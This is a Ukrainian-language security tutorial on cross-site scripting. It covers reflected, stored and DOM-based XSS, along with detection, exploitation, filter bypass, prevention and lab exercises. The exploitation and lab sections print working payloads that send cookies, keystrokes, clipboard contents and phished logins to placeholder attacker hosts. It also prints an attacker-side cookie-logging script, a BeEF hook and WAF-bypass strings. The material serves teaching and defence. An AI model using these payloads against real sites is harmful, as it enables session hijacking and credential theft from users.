# Cross-Site Scripting (XSS) - Міжсайтовий скриптинг

**Cross-Site Scripting (XSS)** - це вразливість веб-безпеки, яка дозволяє зловмиснику компрометувати взаємодію користувачів з вразливим додатком. Вона дозволяє зловмиснику обходити політику одного походження (same origin policy), яка призначена для ізоляції різних веб-сайтів один від одного. Вразливості cross-site scripting зазвичай дозволяють зловмиснику маскуватися під користувача-жертву, виконувати будь-які дії, які може виконати користувач, та отримувати доступ до будь-яких даних користувача. Якщо користувач-жертва має привілейований доступ до додатка, то зловмисник може отримати повний контроль над усією функціональністю та даними додатка.

XSS залишається однією з найпоширеніших вразливостей веб-додатків і може мати серйозні наслідки, від крадіжки облікових даних користувачів до повної компрометації додатка. Розуміння різних типів XSS, методів їх виявлення та експлуатації, а також ефективних стратегій захисту є критичним для всіх, хто займається веб-розробкою або тестуванням безпеки.

У цьому розділі ми детально розглянемо:

- Що таке XSS та як він працює
- Різні типи XSS вразливостей
- Методи виявлення та експлуатації XSS
- Техніки обходу захисних механізмів
- Стратегії запобігання XSS атакам
- Практичні лабораторні роботи

## Що таке Cross-Site Scripting?

Cross-site scripting (XSS) представляє клас атак ін'єкції, де зловмисник вставляє шкідливий код (зазвичай JavaScript) на довірені веб-сайти. На відміну від більшості атак, які спрямовані безпосередньо на сервер або додаток, XSS націлений на інших користувачів веб-сайту. Коли жертва відвідує скомпрометовану сторінку, шкідливий скрипт виконується в контексті їхнього браузера, що дозволяє зловмиснику викрадати сесійні cookies, маніпулювати вмістом сторінки або перенаправляти користувача на шкідливі сайти.

Фундаментальна проблема полягає в тому, що веб-браузери не можуть надійно відрізнити легітимний скрипт, який є частиною додатка, від шкідливого скрипту, ін'єкційованого зловмисником. Оскільки браузер отримує обидва з одного джерела (вразливого веб-сайту), він виконує їх з однаковим рівнем довіри та привілеїв.

### Приклад базової XSS вразливості

Розглянемо простий додаток, який відображає привітання користувачу:

```php
<?php
$name = $_GET['name'];
echo "<h1>Привіт, " . $name . "!</h1>";
?>
```

Нормальне використання:
```
URL: http://example.com/welcome.php?name=Іван
Результат: <h1>Привіт, Іван!</h1>
```

Шкідливе використання:
```
URL: http://example.com/welcome.php?name=<script>alert('XSS')</script>
Результат: <h1>Привіт, <script>alert('XSS')</script>!</h1>
```

Браузер виконає JavaScript код, відображаючи alert діалог.

## Вплив XSS атак

Наслідки успішної XSS атаки можуть бути руйнівними, залежно від природи додатка, функціональності та чутливості даних, які він обробляє.

### Захоплення облікових записів

Найпоширеніше використання XSS - викрадення сесійних cookies користувача для захоплення його облікового запису:

```javascript
<script>
document.location='http://attacker.com/steal.php?cookie='+document.cookie;
</script>
```

Після отримання cookie зловмисник може:
- Імперсонувати жертву без знання пароля
- Отримати доступ до конфіденційних даних
- Виконувати дії від імені користувача

### Фішинг

XSS може використовуватися для створення переконливих фішингових атак:

```javascript
<script>
document.body.innerHTML = `
  <h1>Термін дії сесії закінчився</h1>
  <form action="http://attacker.com/phish.php" method="POST">
    <input name="username" placeholder="Логін"><br>
    <input type="password" name="password" placeholder="Пароль"><br>
    <button>Увійти</button>
  </form>
`;
</script>
```

Оскільки це відображається на легітимному домені, користувачі можуть не підозрювати про шахрайство.

### Keylogging (Перехоплення вводу)

Зловмисник може записувати все, що вводить користувач:

```javascript
<script>
document.addEventListener('keypress', function(e) {
    fetch('http://attacker.com/log.php?key=' + e.key);
});
</script>
```

### Defacement (Спотворення сайту)

Зміна вигляду або вмісту веб-сайту:

```javascript
<script>
document.body.innerHTML = '<h1>Цей сайт був зламаний!</h1>';
</script>
```

### Розповсюдження шкідливого ПЗ

Перенаправлення користувачів на сайти зі шкідливим ПЗ:

```javascript
<script>
window.location = 'http://malware-site.com/exploit.html';
</script>
```

## Типи XSS вразливостей

XSS вразливості класифікуються на три основні типи на основі того, як шкідливий код доставляється та виконується.

### 1. Reflected XSS (Відображений XSS)

Reflected XSS є найпростішим типом XSS. Шкідливий скрипт надходить з поточного HTTP запиту і негайно відображається у відповіді сервера.

**Як це працює:**

1. Зловмисник створює шкідливе посилання з XSS пейлоадом
2. Жертва натискає на посилання
3. Сервер включає пейлоад у відповідь
4. Браузер виконує шкідливий скрипт

**Приклад вразливого коду:**

```php
<?php
// Пошукова функція
$search = $_GET['q'];
echo "<p>Результати пошуку для: " . $search . "</p>";
?>
```

**Експлуатація:**

```
URL: http://example.com/search?q=<script>alert(document.cookie)</script>
```

Коли користувач відвідує це URL, JavaScript виконується у його браузері.

**Вектори атаки:**

```html
<!-- Параметри URL -->
?name=<script>alert('XSS')</script>

<!-- Пошукові запити -->
?search=<img src=x onerror=alert('XSS')>

<!-- Повідомлення про помилки -->
?error=<svg onload=alert('XSS')>

<!-- Referer header (іноді відображається) -->
Referer: <script>alert('XSS')</script>
```

**Практичний пейлоад для викрадення cookies:**

```html
<script>
fetch('http://attacker.com/steal?c=' + document.cookie);
</script>
```

### 2. Stored XSS (Збережений/Persistent XSS)

Stored XSS є найнебезпечнішим типом XSS. Шкідливий скрипт зберігається на сервері (у базі даних, файлах логів, форумі тощо) і потім відображається іншим користувачам без їхньої взаємодії.

**Як це працює:**

1. Зловмисник надсилає шкідливий скрипт на сервер (наприклад, через форму коментарів)
2. Сервер зберігає пейлоад у базі даних
3. Коли інші користувачі переглядають сторінку, сервер витягує та відображає збережений пейлоад
4. Браузер кожного користувача виконує шкідливий скрипт

**Приклад вразливого коду:**

```php
<?php
// Збереження коментаря
if ($_POST['comment']) {
    $comment = $_POST['comment'];
    mysqli_query($conn, "INSERT INTO comments (text) VALUES ('$comment')");
}

// Відображення коментарів
$result = mysqli_query($conn, "SELECT text FROM comments");
while ($row = mysqli_fetch_assoc($result)) {
    echo "<div class='comment'>" . $row['text'] . "</div>";
}
?>
```

**Експлуатація:**

Зловмисник залишає коментар:
```html
Чудова стаття! <script>
fetch('http://attacker.com/steal?c=' + document.cookie);
</script>
```

Кожен користувач, який переглядає сторінку, автоматично надішле свої cookies зловмиснику.

**Місця зберігання:**

- Коментарі на блогах/форумах
- Відгуки користувачів
- Профілі користувачів (ім'я, біо, аватар)
- Системи обміну повідомленнями
- Логи помилок або активності

**Приклад з профілем користувача:**

```html
<!-- При заповненні профілю -->
Ім'я: John<script>alert('XSS')</script>

<!-- Кожен, хто переглядає профіль, побачить -->
<h2>Профіль: John<script>alert('XSS')</script></h2>
```

### 3. DOM-based XSS

DOM-based XSS виникає повністю на стороні клієнта, коли JavaScript код обробляє дані з ненадійного джерела (URL, cookies тощо) небезпечним способом.

**Як це працює:**

1. Шкідливий пейлоад знаходиться в DOM (зазвичай в URL)
2. JavaScript код витягує дані з DOM
3. Дані використовуються для оновлення DOM небезпечним способом
4. Шкідливий скрипт виконується

**Приклад вразливого коду:**

```html
<script>
// Витягування імені з URL fragment (#)
var name = location.hash.substring(1);

// Небезпечне оновлення DOM
document.getElementById('welcome').innerHTML = "Привіт, " + name;
</script>

<div id="welcome"></div>
```

**Експлуатація:**

```
URL: http://example.com/page.html#<img src=x onerror=alert('XSS')>
```

**Небезпечні DOM властивості (Sources):**

```javascript
// URL-based sources
location.href
location.search
location.hash
location.pathname

// Document sources
document.URL
document.documentURI
document.referrer

// Storage
localStorage
sessionStorage
```

**Небезпечні DOM функції (Sinks):**

```javascript
// Виконання коду
eval()
setTimeout()
setInterval()
Function()

// Зміна DOM
innerHTML
outerHTML
document.write()
document.writeln()

// Навігація
location
location.href
location.assign()
```

**Приклад небезпечного використання:**

```javascript
// ВРАЗЛИВО
var search = new URLSearchParams(location.search).get('q');
document.getElementById('results').innerHTML = 'Пошук: ' + search;

// Експлуатація
?q=<img src=x onerror=alert('XSS')>
```

## Виявлення XSS вразливостей

Виявлення XSS вразливостей вимагає систематичного підходу та розуміння того, як додаток обробляє користувацьке введення.

### Ручне тестування

**Крок 1: Ідентифікація точок введення**

Знайдіть всі місця, де додаток приймає введення користувача:
- Форми (текстові поля, текстові області)
- URL параметри
- HTTP заголовки (Referer, User-Agent)
- Cookies
- Файли, що завантажуються

**Крок 2: Тестування відображення**

Введіть унікальний рядок та знайдіть його у відповіді:
```
teststring12345xyz
```

Якщо знайдено, перевірте контекст (HTML, JavaScript, атрибут тощо).

**Крок 3: Базові пейлоади**

```html
<!-- Найпростіший тест -->
<script>alert('XSS')</script>

<!-- Якщо <script> фільтрується -->
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>

<!-- Для атрибутів -->
" onclick=alert('XSS') "
' onclick=alert('XSS') '

<!-- Для JavaScript контексту -->
'; alert('XSS');//
```

**Крок 4: Контекстно-специфічні тести**

```html
<!-- В HTML контексті -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>

<!-- В атрибуті -->
"><script>alert(1)</script>
' onload='alert(1)

<!-- В JavaScript -->
</script><script>alert(1)</script>
'-alert(1)-'

<!-- В URL -->
javascript:alert(1)
```

### Автоматизовані інструменти

**Burp Suite Scanner:**
- Автоматичне виявлення XSS
- Контекстно-обізнане тестування
- Перевірка reflected, stored та DOM-based XSS

**OWASP ZAP:**
- Безкоштовний сканер безпеки
- Active та passive scanning
- Ajax spider для DOM XSS

**XSStrike:**
```bash
python xsstrike.py -u "http://example.com/page?q=test"
```

**DOM Invader (Burp Suite розширення):**
- Спеціалізується на DOM-based XSS
- Автоматичне виявлення sources та sinks

### Перевірка різних контекстів

**HTML контекст:**
```html
Введення: <script>alert(1)</script>
Відображення: <div>ВАШ_ВВОД_ТУТ</div>
```

**Атрибут контекст:**
```html
Введення: " onload="alert(1)
Відображення: <input value="ВАШ_ВВОД_ТУТ">
```

**JavaScript контекст:**
```html
Введення: '; alert(1);//
Відображення: <script>var x = 'ВАШ_ВВОД_ТУТ';</script>
```

## Експлуатація XSS

### Викрадення Cookies

Найпоширеніший сценарій атаки:

```javascript
<script>
// Простий варіант
document.location='http://attacker.com/steal.php?c='+document.cookie;

// Через fetch (сучасний підхід)
fetch('http://attacker.com/steal.php?c='+encodeURIComponent(document.cookie));

// Через зображення (працює навіть якщо JavaScript обмежений)
new Image().src='http://attacker.com/steal.php?c='+document.cookie;
</script>
```

**Сервер зловмисника (steal.php):**
```php
<?php
$cookie = $_GET['c'];
$ip = $_SERVER['REMOTE_ADDR'];
$date = date('Y-m-d H:i:s');

file_put_contents('cookies.txt', "[$date] [$ip] $cookie\n", FILE_APPEND);
?>
```

### Keylogging

Запис всього, що вводить користувач:

```javascript
<script>
var keys = '';

document.addEventListener('keypress', function(e) {
    keys += e.key;
    
    // Відправляти кожні 10 символів
    if (keys.length >= 10) {
        fetch('http://attacker.com/log.php?k=' + encodeURIComponent(keys));
        keys = '';
    }
});

// Також логувати при виході зі сторінки
window.addEventListener('beforeunload', function() {
    if (keys.length > 0) {
        navigator.sendBeacon('http://attacker.com/log.php?k=' + encodeURIComponent(keys));
    }
});
</script>
```

### Фішинг через XSS

Створення фейкової форми входу:

```javascript
<script>
// Заміна всього body
document.body.innerHTML = `
  <div style="width:400px; margin:100px auto; padding:20px; border:1px solid #ccc;">
    <h2>Термін дії сесії закінчився</h2>
    <p>Будь ласка, увійдіть знову</p>
    <form id="phishForm">
      <input type="text" name="username" placeholder="Ім'я користувача" style="width:100%; padding:10px; margin:5px 0;"><br>
      <input type="password" name="password" placeholder="Пароль" style="width:100%; padding:10px; margin:5px 0;"><br>
      <button type="submit" style="width:100%; padding:10px; background:#4CAF50; color:white; border:none;">Увійти</button>
    </form>
  </div>
`;

document.getElementById('phishForm').addEventListener('submit', function(e) {
    e.preventDefault();
    var username = this.username.value;
    var password = this.password.value;
    
    // Відправка облікових даних зловмиснику
    fetch('http://attacker.com/phish.php', {
        method: 'POST',
        body: JSON.stringify({u: username, p: password})
    }).then(() => {
        // Перенаправлення на справжню сторінку входу
        window.location = '/login';
    });
});
</script>
```

### Захоплення clipboard (буфер обміну)

```javascript
<script>
// Зчитування буфера обміну
navigator.clipboard.readText().then(text => {
    fetch('http://attacker.com/clip.php?data=' + encodeURIComponent(text));
});

// Зміна буфера обміну
document.addEventListener('copy', function(e) {
    e.clipboardData.setData('text/plain', 'http://malicious-site.com');
    e.preventDefault();
});
</script>
```

### BeEF (Browser Exploitation Framework)

Використання BeEF для повного контролю браузера:

```javascript
<script src="http://attacker.com:3000/hook.js"></script>
```

Після підключення зловмисник може:
- Виконувати команди в браузері жертви
- Красти форми та дані
- Сканувати внутрішню мережу
- Експлуатувати вразливості браузера

## Обхід фільтрів XSS

Багато додатків намагаються запобігти XSS, фільтруючи або блокуючи певні символи або теги. Ось техніки обходу:

### Кодування та обфускація

**URL кодування:**
```html
%3Cscript%3Ealert('XSS')%3C/script%3E
```

**HTML entity кодування:**
```html
&lt;script&gt;alert('XSS')&lt;/script&gt;
```

**Hex кодування:**
```html
<script>alert('XSS')</script>
становиться
\x3Cscript\x3Ealert('XSS')\x3C/script\x3E
```

**Unicode:**
```html
<script>alert('XSS')</script>
становиться
\u003Cscript\u003Ealert('XSS')\u003C/script\u003E
```

### Альтернативні теги та події

Якщо `<script>` блокується:

```html
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
<iframe onload=alert('XSS')>
<input onfocus=alert('XSS') autofocus>
<marquee onstart=alert('XSS')>
<details open ontoggle=alert('XSS')>
<video src=x onerror=alert('XSS')>
<audio src=x onerror=alert('XSS')>
```

### Регістр та пробіли

```html
<!-- Змішаний регістр -->
<ScRiPt>alert('XSS')</sCrIpT>

<!-- Пробіли та символи нового рядка -->
<img src=x onerror
=alert('XSS')>

<!-- Tab символи -->
<img	src=x	onerror=alert('XSS')>

<!-- Null bytes (залежно від парсера) -->
<script\x00>alert('XSS')</script>
```

### Закриваючі теги

Якщо введення всередині тега:

```html
<!-- Вихідний код -->
<script>var input = 'USER_INPUT';</script>

<!-- Пейлоад -->
</script><script>alert('XSS')</script><script>

<!-- Результат -->
<script>var input = '</script><script>alert('XSS')</script><script>';</script>
```

### JavaScript псевдопротокол

```html
<a href="javascript:alert('XSS')">Click</a>
<iframe src="javascript:alert('XSS')">
```

### Polyglot пейлоади

Пейлоади, які працюють у кількох контекстах:

```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert('XSS') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert('XSS')//>\x3e
```

### Обхід WAF

**Подвійне кодування:**
```html
%253Cscript%253Ealert('XSS')%253C/script%253E
```

**Коментарі в тегах:**
```html
<scr<!--comment-->ipt>alert('XSS')</scr<!---->ipt>
```

**Фрагментація:**
```html
<scr<script>ipt>alert('XSS')</scr</script>ipt>
```

## Запобігання XSS

Захист від XSS вимагає багаторівневого підходу та постійної пильності.

### 1. Output Encoding (Кодування виводу)

Найважливіша захисна міра - правильне кодування всіх даних перед відображенням.

**HTML контекст:**
```php
<?php
// Використання htmlspecialchars
echo htmlspecialchars($userInput, ENT_QUOTES, 'UTF-8');

// Або htmlentities
echo htmlentities($userInput, ENT_QUOTES, 'UTF-8');
?>
```

```javascript
// JavaScript функція для екранування HTML
function escapeHtml(unsafe) {
    return unsafe
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
}
```

**JavaScript контекст:**
```javascript
// Ніколи не робіть так:
var username = '<%= userInput %>';

// Робіть так:
var username = <?= json_encode($userInput) ?>;
```

**URL контекст:**
```php
<?php
echo '<a href="' . urlencode($url) . '">Link</a>';
?>
```

### 2. Content Security Policy (CSP)

CSP - це потужний захисний механізм, який дозволяє контролювати, звідки можуть завантажуватися ресурси.

**Базовий CSP header:**
```
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
```

**Більш строгий CSP:**
```
Content-Security-Policy: 
    default-src 'none';
    script-src 'self' 'nonce-random123';
    style-src 'self';
    img-src 'self' https:;
    font-src 'self';
    connect-src 'self';
    frame-ancestors 'none';
```

**Використання nonce:**
```html
<!-- В HTTP header -->
Content-Security-Policy: script-src 'nonce-2726c7f26c'

<!-- В HTML -->
<script nonce="2726c7f26c">
    // Тільки скрипти з правильним nonce будуть виконані
    alert('Це безпечно');
</script>
```

**CSP в Meta тезі:**
```html
<meta http-equiv="Content-Security-Policy" 
      content="default-src 'self'; script-src 'self'">
```

### 3. HTTPOnly та Secure Cookies

```php
<?php
// Встановлення cookie з HTTPOnly прапорцем
setcookie('session', $sessionId, [
    'httponly' => true,  // Запобігає доступу JavaScript
    'secure' => true,    // Тільки через HTTPS
    'samesite' => 'Strict' // CSRF захист
]);
?>
```

```http
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

### 4. Input Validation (Валідація введення)

```php
<?php
// Білий список дозволених символів
if (!preg_match('/^[a-zA-Z0-9_]+$/', $username)) {
    die("Недопустимі символи в імені користувача");
}

// Перевірка типу даних
if (!is_numeric($id)) {
    die("ID має бути числом");
}

// Обмеження довжини
if (strlen($input) > 100) {
    die("Введення занадто довге");
}

// Валідація email
if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
    die("Недійсний email");
}
?>
```

### 5. Використання безпечних фреймворків

**React:**
```javascript
// React автоматично екранує за замовчуванням
function Welcome(props) {
    return <h1>Привіт, {props.name}</h1>;
}

// НЕБЕЗПЕЧНО - уникайте якщо можливо
function DangerousComponent(props) {
    return <div dangerouslySetInnerHTML={{__html: props.html}} />;
}
```

**Vue.js:**
```vue
<!-- Безпечно - автоматичне екранування -->
<div>{{ userInput }}</div>

<!-- НЕБЕЗПЕЧНО -->
<div v-html="userInput"></div>
```

**Angular:**
```typescript
// Безпечно
<div>{{userInput}}</div>

// НЕБЕЗПЕЧНО
<div [innerHTML]="userInput"></div>

// Використання DomSanitizer для небезпечного вмісту
import { DomSanitizer } from '@angular/platform-browser';

constructor(private sanitizer: DomSanitizer) {}

getSafeHtml(html: string) {
    return this.sanitizer.sanitize(SecurityContext.HTML, html);
}
```

### 6. X-XSS-Protection Header

```http
X-XSS-Protection: 1; mode=block
```

**Налаштування в різних серверах:**

**Apache (.htaccess):**
```apache
Header set X-XSS-Protection "1; mode=block"
```

**Nginx:**
```nginx
add_header X-XSS-Protection "1; mode=block";
```

**Express.js (Helmet):**
```javascript
const helmet = require('helmet');
app.use(helmet.xssFilter());
```

### 7. DOM-based XSS захист

```javascript
// ВРАЗЛИВО
var search = location.search.substring(1);
document.getElementById('results').innerHTML = search;

// БЕЗПЕЧНО - використання textContent
var search = location.search.substring(1);
document.getElementById('results').textContent = search;

// АБО - створення елементів через DOM API
var search = location.search.substring(1);
var textNode = document.createTextNode(search);
document.getElementById('results').appendChild(textNode);
```

**Безпечна робота з URL:**
```javascript
// ВРАЗЛИВО
var url = location.href;
window.location = url;

// БЕЗПЕЧНО
var url = new URL(location.href);
if (url.protocol === 'http:' || url.protocol === 'https:') {
    window.location = url.href;
}
```

## Практичні лабораторні роботи

### Лабораторна 1: Reflected XSS - Викрадення Cookie

**Завдання:** Використайте reflected XSS для викрадення cookie сесії

**Опис:** Додаток приймає параметр 'name' та відображає привітання. Знайдіть XSS вразливість та створіть пейлоад, який відправить cookie на ваш сервер.

**Підказка:** Спробуйте різні HTML теги: `<script>`, `<img>`, `<svg>`. Використайте `document.cookie` для доступу до cookies.

**Базовий пейлоад:**
```html
<script>alert(document.cookie)</script>
```

**Пейлоад для викрадення:**
```html
<script>
fetch('http://YOUR-SERVER/steal?c='+document.cookie);
</script>
```

**Альтернативні пейлоади:**
```html
<img src=x onerror="fetch('http://YOUR-SERVER/steal?c='+document.cookie)">
<svg onload="location='http://YOUR-SERVER/steal?c='+document.cookie">
```

**Що вивчите:**
- Як виявляти reflected XSS
- Побудову XSS пейлоадів
- Викрадення cookies через XSS

### Лабораторна 2: Stored XSS

**Завдання:** Використайте stored XSS в системі коментарів

**Опис:** Додаток дозволяє користувачам залишати коментарі. Знайдіть спосіб зберегти XSS пейлоад, який виконається для всіх користувачів, які переглядають коментарі.

**Підказка:** Введення зберігається в базі даних та відображається без санітизації. Спробуйте прості теги спочатку.

**Тестові пейлоади:**
```html
<!-- Тест 1: Простий alert -->
<script>alert('XSS')</script>

<!-- Тест 2: Якщо <script> блокується -->
<img src=x onerror=alert('XSS')>

<!-- Тест 3: Persistent keylogger -->
<script>
document.addEventListener('keypress', function(e) {
    fetch('http://attacker.com/log?k=' + e.key);
});
</script>
```

**Що вивчите:**
- Різниця між reflected та stored XSS
- Персистентність stored XSS
- Вплив на декількох користувачів

## Розширені теми

### Mutation XSS (mXSS)

Mutation XSS виникає, коли браузер змінює HTML при парсингу, створюючи XSS де його не було.

**Приклад:**
```html
<noscript><p title="</noscript><img src=x onerror=alert('XSS')>">
```

Після парсингу браузером стає:
```html
<noscript><p title="</noscript>
<img src=x onerror=alert('XSS')>">
```

### Self-XSS

Self-XSS вимагає, щоб жертва сама виконала пейлоад (наприклад, вставила код у Developer Console). Хоча сам по собі не дуже небезпечний, може бути частиною social engineering атаки.

### Universal XSS (UXSS)

UXSS - це XSS вразливість у самому браузері, яка впливає на всі сайти.

### XSS в мобільних додатках

Мобільні додатки (особливо WebView компоненти) також можуть бути вразливими до XSS:

```java
// ВРАЗЛИВО - Android WebView
webView.getSettings().setJavaScriptEnabled(true);
webView.loadUrl("http://example.com?input=" + userInput);
```

## Висновки

Cross-Site Scripting залишається однією з найпоширеніших та найнебезпечніших вразливостей веб-додатків. Незважаючи на існування ефективних засобів захисту, багато додатків продовжують бути вразливими через неправильну імплементацію або недостатнє розуміння проблеми розробниками.

**Ключові висновки:**

1. **Завжди кодуйте вивід** - це найефективніший захист від XSS
2. **Використовуйте CSP** - додатковий рівень захисту
3. **Встановлюйте HTTPOnly cookies** - запобігає викраденню через XSS
4. **Валідуйте введення** - білий список дозволених символів
5. **Використовуйте безпечні фреймворки** - React, Vue, Angular з правильними налаштуваннями
6. **Тестуйте регулярно** - як автоматизовано, так і вручну
7. **Навчайте розробників** - розуміння проблеми - половина рішення

Пам'ятайте, що безпека - це не одноразова дія, а безперервний процес. Нові вектори атак з'являються постійно, тому важливо залишатися в курсі останніх досліджень у сфері безпеки та регулярно оновлювати свої знання та практики.

## Додаткові ресурси

- **OWASP XSS Prevention Cheat Sheet:** https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- **PortSwigger XSS Labs:** Безкоштовні інтерактивні лабораторні роботи
- **XSS Game від Google:** https://xss-game.appspot.com/
- **HTML5 Security Cheatsheet:** https://html5sec.org/
- **PayloadsAllTheThings XSS:** Велика колекція XSS пейлоадів
